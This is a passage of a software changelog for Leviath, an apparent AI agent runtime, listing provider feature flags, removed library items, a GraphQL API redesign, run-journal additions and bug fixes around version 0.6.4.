  (`us.anthropic.claude-haiku-5-5` and the other profiles) and OpenRouter
  (`anthropic/claude-haiku-5.5`), each with a 1M-token window, 128K output
  and its list price. Haiku 5.5 costs $0.10 in and $0.50 out per million
  tokens, five times that once a prompt passes 100 000 tokens.
- Each model provider is a cargo feature, all on by default, on
  `leviath-cli`, `leviath` and `leviath-providers`. `cargo install
  leviath-cli --no-default-features --features anthropic,openai` builds `lev`
  with those two and no others; with none at all, only OpenAI-compatible
  endpoints remain. The features are `anthropic`, `openai`,
  `openai-subscription` (Codex), `xai`, `xai-subscription` (Grok), `google`,
  `openrouter`, `bedrock`, `meta`, `ollama`, `meshy` and `rhai` (script
  providers). A configured provider the build left out is skipped with a
  warning, and `lev doctor`, `lev auth login` and a run that routes to it
  name the feature to rebuild with. `lev --version` lists the providers when
  some are missing, and the Docker image takes them as `LEV_FEATURES`.
  Released binaries still carry every provider.
- `leviath_cli::run()` runs the whole of `lev`, so a fork can wrap it in a
  binary of its own: `fn main() -> ExitCode { leviath_cli::run() }`. It
  prints its own help and errors and returns the exit code (0, 2 for a
  refused command line, 1 for a failed command) instead of exiting the
  process. `leviath_cli::run_from(argv)` does the same on arguments the
  wrapper has rewritten first.
- `/ws` and `/ws/agents/{id}` send an `events_dropped` frame, with a
  `count`, when a socket falls behind and the oldest events are dropped
  before it reads them. Announced as the `events.dropped` capability.

### Removed

- **Breaking, library.** Public items nothing called:
  `leviath_tools::has_builtin` and `BUILTIN_FORMATS`,
  `AgentInstaller::list_installed`, `AgentBundler::with_exclude`,
  `leviath_providers::compiled::not_built`, `CapabilityCache::is_fresh`
  (`age_secs` remains), `CodexProvider::with_user_agent`,
  `mime_tables::modalities_read_on` and `files::now_secs` (use
  `leviath_core::duration::now_secs`). `leviath_net::is_restricted_addr`,
  `read_caps::describe_cap`, `leviath_sys::perms::write_atomic_with`, and
  `editor::launch_via` with its `EditorRunOutcome`, are private.
- The Rhai functions `region_pinned`, `region_temporary`,
  `region_clearable`, `region_sliding_window`, `region_compacting`,
  `region_custom` and `region_entry`. Each built a map or a string that
  nothing read; a region's kind is declared in `agent.toml`. The budget
  helpers `tokens_remaining`, `usage_ratio` and `needs_eviction` stay, and
  are now documented on the [Rhai regions](https://leviath.dev/docs/rhai-regions)
  page.
- **REST.** A run object no longer carries `pid`, which was always 0, and
  `?fields=pid` is refused as an unknown field. A run record that still has
  the key loads as before.
- **Rhai providers.** A system block's `cache_hint` for a sliding window is
  the plain string `"SlidingPrefix"`, like every other hint, rather than a
  map carrying a `stable_fraction` nothing read.
- **Library.** `leviath_core` drops the region content schemas
  (`RegionSchema`, `ContentFormat`, `Validator`, `Region::schema` and
  `Region::with_schema`), which no region ever set, the unused
  `ValidationError` and the `BlueprintInvalid`, `LayoutInvalid` and
  `TransformFailed` errors, `RunMeta::touch`, and the serde impls of
  `Region` and `RegionKind`. `leviath_runtime` drops
  `persistence::region_kind_str` for `RegionKind::word`, and
  `interaction_points::restore_interaction_point` with its
  `InteractionPointState`: a resumed run reopens its point as it is placed.
  `taint::resolve_security`, `interaction::request_id_prefix` and
  `CredentialStoreKind::is_keychain`, which only their own tests called, are
  gone. So are `Region::add_tainted_entry`, `EntryContent::with_part`,
  `MimeRegistry::builtin_checked`, `MemoryBlobStore::bytes_for`,
  `interaction::make_interaction_id`, `context_setup::apply_stage_layout`
  and `state::inspect::content_of`, which only other tests called.
- **Breaking, library.** More public items that only tests called. The tests
  now use what production uses, or set a public or private field directly.
  - `leviath_core`: `Region::with_taint_tracking` (use
    `enable_taint_tracking`), `EntryContent::has_stored` (use
    `!is_text_only()`) and `MemorySink::flush_count`.
  - `leviath_mcp`: `ToolDiscovery::server_count` and
    `ToolExecutor::server_count` (`has_client` remains). `ToolDiscovery`
    holds no tool list of its own any more; nothing read it.
  - `leviath_providers`: `compiled::is_compiled`,
    `BedrockProvider::with_pricing_url`, `HttpRefresh::with_token_url`,
    `OAuthTokenSource::with_clock`, `XaiProvider::with_account_url`, and
    `with_poll_interval` on `XaiProvider` and `OpenAIProvider`.
    `ModelMime::takes_mime` is built for tests alone.
  - `leviath_tools`: `ToolContext::with_tools_dir` (`tools_dir` is a public
    field) and `BuiltinTools::with_capabilities`.
    `PlatformCapabilities::from_capabilities` is built for tests alone.
  - `leviath_runtime`: `EmbedEnv::with_mime_registry`, which no embedder
    could reach, and `context_setup::stage_region_budget`.

## 0.6.4 - 2026-09-26

### Changed

- **Breaking, library only.** `leviath_providers::FinishReason::Unknown`
  carries the provider's raw stop reason, so a `match` on the bare variant no
  longer compiles. `FinishReason::label` and `FinishReason::unrecognised` read
  it.
- **Breaking.** The `claude-code` provider is gone. It drove the `claude` CLI
  as a subprocess, had no sign-in of its own, read every unrecognised stop
  reason as a finished answer, and put the account's email address into every
  call. The `[providers]` keys `claude_code_enabled`, `claude_code_binary` and
  `claude_code_effort` are unknown keys now: a config that still has them
  loads, and `lev doctor` names them. `lev setup` has no `--claude-code` or
  `--claude-code-effort` flag. A `default_provider`, `provider_order` or
  `fallback_order` entry of `claude-code` no longer names anything, so a
  bare model name routes to the next provider in the order. The setup wizard's
  import of MCP servers from `~/.claude.json` and `.mcp.json` is unchanged.
- **Breaking, GraphQL only.** The whole schema now follows one grammar, and a
  type's suffix says what it is for. Every object a client reads is an
  `XOutput`, and every one of them has an `XInput` that mirrors it field for
  field, each field wrapped in the filter its type is compared with, plus
  `and`, `or`, `not` and `isNull`. A list of `X` is filtered with an
  `XListInput` (`some`, `every`, `none`), a union with one field per variant,
  and an enum with an `XFilter` (`eq`, `ne`, `in`, `notIn`, `isNull`). The
  mirror is generated by `#[mirror]`, a new published crate
  `leviath-graphql-derive`, so the two halves cannot drift. Every listing takes
  `filter`, `orderBy`, `first` and `after` and answers an `XConnection` of
  `results`, `cursor` and `total`, where `total` is counted only when it is
  selected; the run listing walks lazily, opens no file for a run the cheap
  half of the filter drops, stops at the page, and resumes after the last item
  a cursor named rather than re-reading anything before it, with no scan cap.
  Every mutation is `verbNoun(request: VerbNounRequest!): VerbNounResult!`
  carrying the entity it changed, with `deletedId` for a delete, `skipped` and
  a `SkipReason` for a bulk act, and `@oneOf` inputs where two fields would
  have contradicted each other; `pauseRuns`, `resumeRuns`, `cancelRuns` and
  `deleteRuns` take the same `RunInput` the listing does, and a spawn can
  carry attachments. Everything the config can write it can now read back,
  under the same names, with secrets as `hasX`; MCP servers, mime rows, scripts
  and yolo profiles round-trip the same way, and a yolo profile is written one
  table at a time rather than as the whole file. Subscriptions split into
  `runEvents`, which takes the run filter, `machineEvents` and
  `updateJobEvents`; every frame carries `seq` and `at` through the `Event`
  and `RunEvent` interfaces, a `SubscriptionOpenedEvent` opens every stream,
  and `EventsDroppedEvent` says how many frames a slow client missed. Ids
  travel as `ID` everywhere, closed vocabularies are enums, and the seven
  unpaged root lists are connections. The SDL prints a one-line description on
  one line. A page of a descending `executions`, `inferences`, `interactions`,
  `contextChanges` or `contextHistory` listing after the first answers with the
  right items; before this the second page was empty. A query refused before
  it runs, for an unknown field, a bad enum value or a depth or complexity
  limit, now carries `extensions.code` like every other failure, and the
  complexity limit counts what a listing asks for rather than how many words
  the query has.

### Fixed

- Leviath no longer caps `encoding_rs` below 0.8.40 for the projects that
  depend on it. The built-in YAML output check now uses `saphyr-parser`
  instead of `yaml-rust2`, whose default `encoding` feature pinned it. The
  check reads parse events and never expands an alias, so a YAML answer that
  uses anchors and aliases is now checked like any other instead of being
  let through unchecked.
- A tool call that arrives with no id is given one, and a tool call that
  names no tool fails the reply as malformed. Anthropic, Bedrock and every
  OpenAI-compatible endpoint let an empty id through, which pairs with every
  result and answers every prompt, and let an empty name through, which the
  runtime then refused as a call to `''` and sent back to the model as if it
  had asked for that. The same two rules now hold on every buffered and
  streamed path, Ollama and provider scripts included, in one place each.
- A content block a provider sends that this build does not read is logged as
  a warning naming its kind, then skipped, on Anthropic's buffered and
  streamed replies and on Bedrock's. It was dropped in silence, so a reply
  that arrived as a block kind Leviath did not know read as an empty answer
  with nothing in the log to say why.
- An `error` event on Anthropic's stream is the request's error, with the
  API's own kind and message: an `overloaded_error` gets the capacity-sized
  wait a buffered 529 gets, an `api_error` the blip-sized one, and a
  `rate_limit_error` reads as the rate limit it is. The event was dropped, so
  the stream then ended without a stop reason and the run recorded a dropped
  connection in place of the overload or refusal the API had named.
- `lev daemon install` writes the home into the service unit's `LEVIATH_HOME`,
  not the data root under it. The daemon joins `.leviath` onto its home
  itself, so the unit sent a supervised daemon to `~/.leviath/.leviath`: an
  empty directory with no config, so no providers, no `allow_env_vars` and no
  agent permissions, while the `lev` commands in your shell read `~/.leviath`.
  The stdio capture stays at `~/.leviath/daemon.stdio.log`. Run
  `lev daemon install` again to rewrite the unit.
- An interaction request id is drawn by the daemon rather than taken from the
  provider's tool-call id, so two prompts from one run can no longer share
  one. A provider numbers its calls within one message, so a run's second turn
  asked under `call_1` again; the hub then refused the second prompt as a
  duplicate and never announced it, and a client driving its inbox off the
  event stream saw the run park and nothing else. The id is now
  `<run>-<kind>-<n>`, counted per run for the run's life. The tool call a
  prompt is about is on the prompt itself.
- A pause, resume or cancel that reaches a run in the moment it finishes no
  longer overwrites its finished status: `POST /api/agents/{id}/cancel` and
  its two siblings answer 409 in that race, and a GraphQL bulk act reports
  the run under `skipped` as `ALREADY_FINISHED`. The record was read once,
  before the request went to the daemon, and a run that finished in between
  was forced onto `cancelled` on disk.
- **Breaking, GraphQL only.** The schema filters by shape. One set of scalar
  filters - `StringFilter` (`eq`, `ne`, `in`, `notIn`, `contains`,
  `startsWith`, `endsWith`), `IntFilter`, `DecimalFilter` and `TimestampFilter`
  (`eq`, `ne`, `in`, `notIn`, `lt`, `lte`, `gt`, `gte`), and `BooleanFilter`
  (`eq`, `ne`) - is now what every filter input in the schema is built from, so
  a predicate nobody thought to add a field for is one you can write today.
  `RunFilter` gains `and`, `or` and `not` over filters of its own type, plus
  `title`, `task`, `blueprintName`, `yoloProfileName`, `unattended`,
  `startedAt`, `updatedAt`, `ageSecs`, `workingSecs`, `costUsd`, `waitReason`
  and `waitReasonIn`. Every field set in one filter object has to hold, and a
  field the run has no value for satisfies nothing - wrap it in `not` to find
  those runs.

  Four things move, and a client has to be edited:
  - `runs(ids:)` is now `runs(filter: { ids: })`, so an exact-id fetch composes
    with the rest of the predicate instead of excluding it. Named on the filter
    the request passes, it still says which runs to read and still reports the
    ones it cannot find in `missing`.
  - `topLevelOnly` and `subAgentsOnly` are gone, replaced by
    `scope: ALL | TOP_LEVEL | SUB_AGENTS`. They were two booleans for one
    three-way choice, and setting both was a contradiction the server had to
    refuse.
  - `parent` and `descendantOf` are `ID` rather than `String`, and setting two
    parentage fields at once is no longer refused: they intersect, like every
    other pair of fields on one filter object.
  - `filter.since` is gone. `startedAt` and `updatedAt` take a whole
    `TimestampFilter`, so polling is `updatedAt: { gte: <serverTime> }` and
    every window either side of it is expressible too. `GET /api/runs?since=`
    is unchanged.

  `query`, `queryIn`, `sort` and `ascending` describe the listing rather than a
  run, so they stay on the filter the request passes and are refused inside
  `and`, `or` or `not` rather than quietly ignored.

- **Breaking, GraphQL only.** `blueprints` takes a `BlueprintFilter` and pages
  by cursor. `blueprints(query:, exact:, skip:)` becomes
  `blueprints(filter: { query:, names:, name:, version:, description:, and:,
  or:, not: }, first:, after:)`. The offset `skip` is gone: a blueprint
  installed or removed mid-walk shifted every later page, and the cursor names
  where you got to instead. `endCursor` is now an opaque token like every other
  cursor in this API rather than the blueprint's name, and it is minted only
  when another page follows. A name in `names` that is not installed still
  lands in `missing` rather than failing the request.

  The REST run listing is untouched: its query parameters, its filters and its
  cursors are exactly what they were.

- **Breaking, GraphQL clients:** `BlueprintInput` is a pure reference to an
  installed blueprint - `{ name: String!, digest: String }` - and
  `validateBlueprint` takes the manifest as arguments of its own:
  `validateBlueprint(content: String!, name: String)`. A query that sent
  `blueprint: { content: "..." }` to it becomes `content: "..."`, and a `name`
  beside it still scopes the check to that installed blueprint's directory so
  its scripts resolve. `spawnRun`, `scripts`, `tools` and the run filter keep
  taking `blueprint:`, and what they send is unchanged: a `name`, plus a
  `digest` to pin the revision. The field is required now, so a reference that
  names nothing is refused by the schema rather than by the server. The REST
  routes are untouched: `POST /api/blueprints/validate` takes the same body and
  answers the same shape.

- `callback_secret` without a `callback_url` is refused rather than accepted and
  dropped. The secret signs the callback body, so a request that sends one and
  no URL is asking for a signed callback that can never fire, and accepting it
  left somebody believing they had set one up while the credential went nowhere.
  Both `POST /api/agents` and `spawnRun` refuse it, since they are one spawn
  underneath; the refusal names the missing field and never echoes the secret.

- A lifecycle mutation answers with the run as the act left it. The daemon
  applies a pause, resume or cancel to its world before it answers and writes
  the record a moment later, so the answer now waits for the act to show in the
  record: `pauseRun` reads `PAUSED`, `cancelRun` reads `CANCELLED`, and
  `resumeRun` reads whatever the run went back to doing. A run slow to write its
  record is answered with the record as it stands rather than held any longer.

### Added

- An inference attempt's journal record says how the answer ended.
  `finish_reason` is `complete`, `token_limit`, `tool_call`, `stop`, or
  `unknown` for a reason this build does not recognise, and `stopped_for`
  carries the provider's own words for an `unknown` one. GraphQL reads them as
  `finishReason` and `stoppedFor` on `InferenceAttemptOutput.outcome`, null on a
  failed attempt and in a journal written before they existed. The stage log
  gets a `[warn]` line when a stop was unrecognised; the reply is still the
  answer. Until now the variant that promised this was recorded nowhere, so a
  content filter or a gateway's own stop marker passed as a finished answer
  with no trace.
- A stage records what it actually ran on. Each entry in the stage ledger gains
  `models`, the provider and model pairs that stage ran an inference against, in
  the order it first reached each. A list rather than one value because a stage
  that fails over runs on more than one: the first entry is where it started, the
  last is where it ended up, and one entry means it never moved. It is on the
  GraphQL `StageRecord` as `models { provider model }`, on
  `GET /api/agents/{id}/stages` as `models`, and announced as
  `runs.stages.models`.

  A pair is recorded where a call is billed rather than where a stage picks its
  model, so choosing a model is not running on one. A stage the run never
  entered, a stage whose first call has not come back, and a stage whose only
  provider could not be reached all answer null rather than an empty list. So
  does every stage of a run that finished before this, and none of them is
  filled in from the run's own `model`, which is the entry stage's resolution
  and wrong for every stage after it.

  `RunFilter` gains `stageProvider` and `stageModel`, each a `StringFilter`, and
  a run matches when any one of its stages ran on something the filter accepts.
  They compose inside `and`, `or` and `not` like every other field, and they are
  answered from the run's own record, so filtering ten thousand runs by model
  opens no more files than listing them does.

- `lev respond` takes the start of a request id, not only the whole thing. An
  id names the run that raised the question, so it runs to forty-odd characters
  and a person answering a prompt was retyping all of them; the run's own id is
  usually enough. The start has to fit exactly one open interaction. One that
  fits two is refused with both listed and nothing answered, because an answer
  sent to the wrong run approves work nobody looked at. An id given in full
  always answers that interaction, even where longer ids begin with it, and one
  that fits nothing reports `no such open interaction` as before. Matching is
  from the start of the id only: the tail is the part two runs are most likely
  to share. The CLI alone reads a short id - a program sends back the id it was
  handed, so `POST /api/agents/{id}/interaction` and `answerInteraction` are
  unchanged.

- A run can be asked to journal the exact request it sent the model, once per
  provider attempt. **Off by default**, because a captured request is the whole
  prompt: it holds whatever the run's context held, including file contents a
  tool read, command output, and anything somebody pasted, and a run directory is
  a plain file. Turn it on for a machine with `[observability]
  capture_model_input`, or for one run with `capture_model_input` on
  `POST /api/agents` and `captureModelInput` on `spawnRun`. There is no size
  cap, deliberately: every call re-sends the window, so a captured run's journal
  grows by roughly the context size per attempt, and a truncated prompt that
  reads like a whole one would be worse than a large file. Each entry says
  whether the body is there, was never taken, was scrubbed or aged out, so a
  reader can tell "never captured" from "captured and gone". The parameters that
  were really in force after resolution, an identifier for the tool set the model
  was offered, the version of the assembly that built the request, and a
  fingerprint of the window it came from are recorded whether capture is on or
  off. Read it all back on `InferenceAttempt.modelInput`. There is no mapping
  from context regions to places in the request, because assembly keeps none and
  an inferred one would not be evidence.

- `node(id:)` over GraphQL fetches anything with a globally unique id from that
  id alone: a run, one revision of a blueprint, a registered script, a
  configured MCP server, a yolo profile, an update job or an export. Each of the
  seven implements the new `Node` interface, so an id that arrived with no type
  attached, from a webhook payload or a pasted link, is one request rather than a
  guess at which field to ask. The three that are keyed by a name carry the kind
  in the id (`mcpServer:docs`, `yoloProfile:careful`, `script:tool@coder:redact`)
  and a script's carries the blueprint it belongs to, because a name alone is
  unique only within its own kind. An id that names nothing answers null rather
  than failing: a deleted run, an expired export and a typo are the same answer.
  `Model` is deliberately not a `Node`, because a model id is the provider's own
  and two providers can both serve `gpt-5.5`.

- A context change is recorded as the transaction it is. One write to one region
  is the smallest thing that happens and rarely the whole of what happened: a
  compaction summarises one region and empties another, a stage edge clears four,
  a resume rebuilds every region there is. Each of those is now one record,
  carrying every region it touched with that region's contents digested before
  and after and its token count either side, and naming the window's revision
  before and after the whole transaction. The cause vocabulary is unchanged. A
  change also names the tool execution that committed it, where one was being
  handled - a `context_*` or `todo_*` tool, a mime tool, a submission - and names
  none for the writes that happen outside any call. `contextChanges` serves all of
  it, with the journal position of each record.

- A context window has a revision: a content address of what it holds, derived
  from every region's contents and budgets. It is the same value a change record
  carries either side of itself, so a change joins to the windows it moved
  between, and `contextSnapshot(revision:)` reads one back. That read is
  immutable by construction. A revision is derived from content and the journal is
  append-only, so it resolves to exactly the content it was minted from - no later
  write can change what a revision means, and asking for one can never come back
  with what the run holds now.

- A tool execution says what it is connected to. `visit` is the stay in a stage it
  belongs to, which is the key to correlate on: a stage entered three times has
  one index, and the iteration restarts on every entry. `requestedBy` is the trip
  to the provider whose answer asked for the call, which no client could work out
  for itself - a failover means the answer came from a provider the attempt before
  it did not go to. `contextChanges` is what the call committed to the window, and
  is independent of how the call ended: one that succeeded may have committed
  nothing, and one that failed may have committed something first.
  `producedArtifacts` is the files it produced, read from the journal as it
  produced them rather than from the run's answer, which keeps only the latest
  submission's files and says nothing about which call made them. Each is null or
  empty where the journal did not record the connection, never a guess.

- A stay in a stage has an id minted when the run enters it, and a trip to a
  provider has one minted before its request goes out. Both were identified by
  position until now, which nothing outside the file they sit in could rely on: the
  per-stage visit list keeps the earliest 128 stays, so the hundred and
  twenty-ninth visit took the first one's identity, and an attempt's number
  restarts at every call.

- A batch of calls the dispatcher answers without the tool lane - context tools,
  refusals, gate denials - is journaled like any other, so a run's `executions`
  are every call the model made rather than only the ones something ran
  asynchronously. Such a batch is never a *pending* batch: a resume re-issues it
  rather than replaying it, because a replay lands recorded results in the
  conversation without redoing a context tool's write.

- The journal records why a context window changed, not only what it then held.
  Every write that can name its cause records one beside the snapshot: a region
  seeded at spawn or on stage entry, a message delivered into the run, the
  model's own reply, a routed tool result, a part the model produced, a
  compacting region summarising itself, a stage-edge transform, a `context_*` or
  `todo_*` tool the model called, a region or stage hook, a fan-out worker, an
  interaction point, a resume rebuilding the window, and the runtime's own
  bookkeeping. Each entry names the region, the cause, the entries that arrived
  and left, and how its token count moved, so a window that lost its plan no
  longer reads the same whether a compaction took it, a transform cleared it, or
  the model released it. No content is written: the snapshot recorded beside it
  already carries the window. `fold` hands them back as `context_changes`.

- The journal records one entry per trip to a provider, so a retried call and a
  first-time success no longer read the same. Each entry says which attempt it
  was, which provider and model it went to, whether it succeeded, how the failure
  was classified, how long the attempt took and how long the run slept before it,
  beside a hundred-byte digest of the request. Two attempts carrying the same
  digest are the same request sent twice, which is the question a retry raises;
  no request or response body is written. A move to another provider is its own
  entry, naming what it left and what it took, so a run that changed model no
  longer looks like one that was always configured that way. `fold` hands both
  back as `attempts` and `failovers`.

- `lev serve` answers GraphQL at `POST /graphql`, beside its REST routes. One
  request names exactly the fields it wants, at any depth, and a field nobody
  selected is never read from disk: a fleet view that costs a listing plus one
  request per waiting run over REST is a single request here. It is not a layer
  over the REST routes. Both surfaces call the same code inside the server, so
  the two cannot drift, and the same bearer token, request cap and deadline
  apply. This release serves the run listing, with its filters, keyset paging
  and search, and the pause, resume and cancel mutations, which answer with the
  run as it is afterwards. Failures carry `extensions.code`, so a client
  branches on a word rather than on message text. Queries are bounded by depth,
  complexity and page size before any of them runs. The schema is published as
  `leviath.graphql` beside the OpenAPI spec, generated from the server's own
  types and held to them by a test. See [the GraphQL
  docs](https://leviath.dev/docs/graphql).

- Blueprint writes over GraphQL (`createBlueprint`, `updateBlueprint`,
  `deleteBlueprint`), the four checks that write nothing as queries beside them
  (`validateBlueprint`, `validateScript`, `validateConfigKey`,
  `testYoloProfile`), and the first of the admin mutations
  (`addMcpServer`, `removeMcpServer`, `putMimeRow`, `deleteMimeRow`) behind
  `--allow-admin`. Without that flag they are invisible to introspection and
  refused with `FORBIDDEN`, which is the closest a single built schema comes to
  the REST side's unmounted route. Creating a blueprint whose name is already
  installed now answers `409` rather than replacing it silently, on both
  surfaces.

- `deleteRuns` over GraphQL, taking exactly one of `ids` or `before`, and
  reporting partial success rather than refusing a sweep because one run in it is
  still going. The checks behind it moved into the service layer with the rest,
  so a sub-agent's refusal now keeps its own kind (missing stays missing, live
  stays a conflict) instead of being flattened on the way out.

- The machine's own state over GraphQL: `config` (with every secret left out),
  `doctor`, `mcpServers`, `yoloProfiles`, `mime`, `scripts` and `directories`.
  Each REST handler behind these was split so both surfaces run the same read,
  rather than one of them growing a second copy of the walk.

- Short-lived signed links on the byte routes, so a browser can show a run's
  files. The three byte routes now also accept an `exp`/`sig` pair in place of
  the bearer token, which is what an `<img src>` or a download link needs: a
  header cannot be set on either, and the alternative a client writes without
  this (fetch with the token, hold the bytes, mint a blob URL) is real work. A
  link opens one path, lasts five minutes, and opens byte routes only; the
  signing key is random per server process and never written down, so a restart
  invalidates every link it handed out. GraphQL mints them: `blobs`, `artifacts`
  and `fileUrl` on a run.

- The GraphQL write side: `spawnRun`, `sendMessage` and `answerInteraction`,
  each answering with the run as it is afterwards, plus `openInteractions`, the
  approval inbox. Answers take exactly one variant, decided by the request's own
  kind, so there is no combination to get wrong; `feedback` is refused beside an
  approval, because it is what the model reads instead of the call; and a second
  answer to one request reads as `accepted: false` rather than as an error, since
  two people clicking one prompt is ordinary. The spawn refusals are the
  server's own decisions (`--workdir-root`, `--no-remote-yolo`, the outbound URL
  policy), and both surfaces now make them in one place.

- Live frames over GraphQL, at `GET /ws/graphql`. A subscription names the frame
  types it wants and the runs it is about, and both filters are applied on the
  server, before a frame is serialized: a console watching one run of five
  thousand is handed one run's frames rather than the fleet's.
  `includeDescendants` adds the sub-agents of those runs as they spawn, so a
  fan-out needs no re-subscribe. A subscription that falls behind now receives an
  `EventsDropped` frame saying how many frames it missed; `/ws` skips a slow
  listener silently, which reads exactly like a quiet run.

- Exporting the run store, as one file. `bulkExportRuns` over GraphQL starts a
  job and answers immediately, however large the store is; `bulkExport(id:)`
  polls it, and hands back a signed link to `GET /api/exports/{id}` once the
  file is written. The body is JSONL, one run per line, written a run at a time
  and never held whole in memory, so a reader can start on it before the writer
  has finished. The filter is the run listing's own, and `fields` narrows each
  row to the names it uses, with an unknown name refused rather than dropped:
  a column quietly missing from an export is discovered downstream, by somebody
  who did not ask for it. A file and its job record are kept for an hour and
  removed together, so neither outlives the other.

- The whole manifest over GraphQL, field by field. A stage carries its model
  block, its tool routing and permissions, its checkpoints, its output shape, its
  hooks, its fan-out and the edges out of it with their conditions, transforms and
  gates; a blueprint carries its dependencies, the mime rows it ships, its
  sandbox, its summarizer, its file tracking and what it would like to run
  unasked; a region carries its budget, its policies and what seeds it. A setting
  the author left out reads as null rather than as its default, and
  `Stage.effective` is the resolved answer beside it: the batch hint, the shell
  hint, the nudge, the sandbox and taint tracking, each resolved stage over
  blueprint over this machine's config. Two revisions of one blueprint are two
  ids, so "what did this run execute" and "what is installed now" stay separate
  questions.

- A run's files, one file's text and its context history over GraphQL, beside
  the run they belong to: `files` answers either what the run recorded changing
  or what is in its working directory now, a level at a time; `fileContent` reads
  a window of text and says where the next one starts; `contextHistory` pages the
  window's own history, newest first on request. Also `parent`, `currentStage`
  and `interaction` on a run, so "what is this waiting for" and "where did this
  come from" are fields rather than requests. The REST routes behind these were
  split so both surfaces run one implementation, which is also how the GraphQL
  listing gained the containment check the read path already had: a relative
  directory resolves against the run's working directory, and one that walks out
  of it is refused rather than followed.

- The machine's own state and the acts that change it, over GraphQL: `daemon`,
  `update` and `updateJob(id:)` as fields, and, behind `--allow-admin`,
  `updateConfig`, `putScript`, `deleteScript`, `runDoctorLive`, `makeDirectory`
  and `startUpdate` as mutations. `updateConfig` carries the REST route's three
  states per setting (absent leaves it, `null` clears it, a value sets it) rather
  than flattening them, and `putMimeRow` now takes the whole row, including its
  token rule and magic bytes, which until now were REST-only.

- The rest of the admin surface over GraphQL: `providerSignIn`,
  `providerSignOut` and `checkProvider` for a subscription's stored sign-in,
  `testMcpServer` and `loginMcpServer` for a server, `probeModels` for an
  OpenAI-compatible endpoint, and `putYoloProfiles` for the profiles file. Each
  goes through the same code its REST route goes through, which meant lifting six
  more handlers into the service layer; asking for a sign-in that is already
  waiting now answers with that sign-in's URL rather than only refusing, on both
  surfaces, because the URL is what a client needs either way.

- Three more ways to narrow a run listing, on both surfaces: a whole subtree
  (`descendant_of=` / `descendantOf`), sub-agents only (`parent=sub` /
  `subAgentsOnly`), and one blueprint's runs (`blueprint=`). A subtree is walked
  once from the index's own parent map rather than a pass per level, so a fan-out
  that fanned out again is still one traversal. Setting two of the tree filters at
  once is refused rather than resolved one way. Also `acceptsMessages`, `blobUrl`
  and `artifactUrl` on a run, `path` on an artifact, `active` on a stage visit, and
  `adminEnabled` on the config, so a settings screen can tell whether a save will
  be allowed before it offers one.

- The three checks that answer without changing anything, over GraphQL:
  `validateConfigKey` for a key's format, `validateScript` for whether a script
  compiles, and `testYoloProfile` for what a profile would do with one call. None
  is behind `--allow-admin`, because none of them dials anything or writes
  anything, and a form that checks as somebody types should not need the flag.

- What a run did, over GraphQL: `Run.executions` pages over the run's journal,
  so it holds the attempts a context window no longer shows. A call a gate
  refused, one that failed and was reissued, one a restart cut off: each carries
  its own id, its outcome, the stage and iteration it belonged to, and the byte
  position of the record that dispatched it. Results are a field of their own,
  read one record at a time, because a single result can be a whole file. Each
  call is typed by its tool, so a `ShellCall` has a command where a
  `ReadFileCall` has a path, and every call also carries the arguments exactly
  as the model sent them. A call whose arguments do not fit its tool comes back
  untyped with a reason rather than tidied. The same typed call answers what a
  person is being asked to approve, which used to name the tool without saying
  what it would run. Announced as `graphql.executions`.

- What a run asked, over GraphQL: `Run.interactions` pages over the same
  journal, and is the only record that a run stopped and asked a person
  something at all. Once a tool has read the answer, a granted call reads no
  differently from one no policy ever stopped, and the scope a person chose
  (this call, this stage, the rest of the run) is otherwise gone the moment
  it does. Each entry carries its kind, the tool an approval was for, the
  prompt and stage, and a typed settlement: whether it was answered, timed
  out, or cancelled, with the approval, choice, text and feedback filled in
  only when it was answered. The settlement's widest approval scope is
  spelled `RUN` here, where the REST journal writes `session` for the same
  thing. Announced as `graphql.interactions`.

- What a run's provider calls took, over GraphQL: `Run.inferences` pages the
  attempt records in its journal, one entry per trip to a provider. Each carries
  the provider and model asked, which attempt it was, how it ended, what the
  retry loop did next, how long the attempt took and how long the run slept
  before it, beside the digest that says whether two attempts sent the same
  request. The move to another provider is a nullable field on the attempt it
  followed rather than a listing of its own: the journal records it a tick later,
  from the tick loop that decided it, and pairing them here saves every client
  the join. Announced as `graphql.inferences`.

- Why a run's regions changed, over GraphQL: `Run.contextChanges` pages the
  change records in its journal, naming the region, the cause, the entries that
  arrived and left, and how the region's token count moved. `Run.contextHistory`
  goes on serving the window snapshots, and both fields now say which of the two
  they are: a region that lost its plan looks identical in a snapshot whether a
  compaction took it, a transform cleared it, or the model deleted it. Announced
  as `graphql.context_changes`.

### Fixed

- An answer to a question could reach the wrong run. Two runs in one daemon
  asking about the same tool call raised the same request id, because the id was
  the provider's tool-call id with a word in front of it and nothing about the
  run. The daemon holds every run's open questions in one place keyed by that id,
  so the second question replaced the first: the first run was handed the neutral
  answer, which a tool approval and a taint gate both read as not-approved, and
  the person who then answered what they were looking at answered the second run
  instead. Nothing was written down either way, so a run that had quietly been
  refused looked like one somebody refused.

  A request id now leads with the run that raised it, the way an interaction
  point's already did, so two runs cannot produce one id whatever their provider
  names its calls. Ids are longer; they were always opaque, and `lev respond`,
  the REST and GraphQL answer routes, the dashboard and the ACP bridge all echo
  the one they were given.

  Behind that, two ways a provider could hand out a colliding call id in the
  first place are closed. A provider that minted ids from a counter on its own
  object handed out the same ones again after a provider-credential edit
  rebuilt that object under runs already going; every provider that mints an
  id now draws it from the same process-wide source `ollama` uses, which
  survives both a second provider and a restart. A Gemini reply with the id
  missing, and a Rhai provider script that names no call, used to leave the id
  empty, which pairs with every result and answers every prompt; both now get a
  minted one.

  Two questions meeting under one id is now refused rather than resolved
  silently: the question already open is the one kept, because somebody may be
  reading it, the arriving one is answered neutrally, the daemon logs an error,
  and the journal records the refusal as its own settlement (`REFUSED` over
  GraphQL) rather than as a denial nobody made.

### Changed

- Six GraphQL booleans read as booleans. `BlueprintMimeRow.text`,
  `MimeRow.text` and the `text` field of the `MimeRowInput` a `putMimeRow`
  takes are now `isText`; `SandboxConfig.network` is now `allowNetwork`;
  `FileEntry.outsideWorkdir` is now `isOutsideWorkdir`; and
  `UpdateBlueprintEntry.changes` is now `hasChanges`. Each answers the same
  yes or no it always did, so updating a client is a rename in the selection
  set and, for `putMimeRow`, in the row you send. The REST routes are
  untouched: `GET /api/mime` still answers `text`, a sandbox block in a
  manifest is still written `network = true`, `GET /api/runs/:id/files` still
  answers `outside_workdir`, and `GET /api/update` still answers `changes`.

- The GraphQL API names a run a run. `spawnAgent` is now `spawnRun`, and
  `pauseAgent`, `resumeAgent` and `cancelAgent` are now `pauseRun`, `resumeRun`
  and `cancelRun`. They answer with a `RunPayload`, which is what `AgentPayload`
  is now called, and `spawnRun` takes a `SpawnRunInput`, which is what
